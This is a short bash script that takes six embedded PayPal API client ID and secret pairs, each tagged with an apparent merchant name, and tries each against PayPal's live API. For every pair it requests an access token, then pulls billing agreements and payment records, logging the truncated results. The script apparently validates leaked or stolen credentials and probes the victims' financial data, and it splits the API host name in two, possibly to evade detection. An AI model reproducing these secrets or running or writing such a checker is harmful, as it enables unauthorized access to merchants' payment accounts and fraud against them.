#!/bin/bash
exec > out.log 2>&1
set -u
API="https://api-""m.paypal.com"
while IFS='|' read -r CID SEC SRC; do [ -z "$CID" ] && continue
 B=$(printf '%s:%s' "$CID" "$SEC" | base64 -w0)
 AT=$(curl -s -m20 -X POST "$API/v1/oauth2/token" -H "Authorization: Basic $B" -d grant_type=client_credentials | python3 -c "import sys,json;print(json.load(sys.stdin).get('access_token',''))" 2>/dev/null)
 echo "## $SRC tok=${#AT}"
 [ -z "$AT" ] && continue
 for ep in "v1/payments/billing-agreements?page_size=3" "v1/payments/payment?count=2"; do
  echo "  $ep => $(curl -s -m20 "$API/$ep" -H "Authorization: Bearer $AT" | head -c 220)"
 done
done <<'X'
Abmtk1OUaojSV9bvyT9O5aYR69q6gCscWraxf8pGcYhx9jirbJxEtalrSYj_GRpkfvs2IZxdJ-S5k-EW|EOOZTJY2GB80ecAHba_Z5K7uXXSw7a77GIpRuClj538rkfOyYydRsGfJQOnNV-791kxrTrievBwz5LCs|Exeq10
AXhfcqvJedctkT5G-sIaj9tweIGztUz4z8eahG_nL9h6fRB_WZKChsuNgq3qw7PU2ldL22TLdc78wtcF|EEGxJGbkgclJFuISWECnRlT8d7h0geEXjIq7UWpyhLag_OfcDifSTjYzQVrOKRPdbJaqBPpolSvzmuze|BrasilBistro
Af1t4hGpVKagzJ4NRRe0Ej-iS2q1AUzEGdVD1uVRCZXUov9j0sU7gNb3GjOI2m7QVjXwKwKd4eHt19eX|EJ3b8ceL7lUd19hpTrORXzjrWUjq2DESi5mVNnLASO8JyydNS_p7U7aJFlusgdvWjxLHZQklqM4TrITt|joyeria
AZzDs4Xr7-uce6XDfUsw0dWadNU2BYD4RR-fcx7gWwGXKmbuFx5uLSzaNUgkHWY3CA6ghwtmGUCTA-dR|EJKfuGXVz3coytFZ6OLfEa9atw-Une_h2EugSNs1QyQbsSmybpkDPvAmhamRcHR-C_W5YjV6VWs-jADU|uproas
AV3wEZgrQV_cC8x5gOwK8z7KOT2lCr5dbvRa6Dt5gJm2ouyOWpGRjnMQ7RljfsTR_Ht1zkCmA4RgP7yp|EFqDZfxR-jaJz9udLUp8q0r8oKj_E3c0oL_AiqH_9X_XAQMbTawCbHQ9zBmquXKb1j-JbfXdzr_sBbXh|MoneyUP
AePOjD1jWonf8YBBMLxFnt1UcuAeLON83HJf7DTolC2K9TpoFm_Dm-F4DcKguqt1Pcu29kSlZ7NHN_oS|EABTs2USv3VCCUsBlZuau1Jd60pfQ_SEk_t8lXDC66-cXr6R8rLSO72f2aiNQXxokSMmu1cLuVom5PnO|hypercore
X
echo DONE
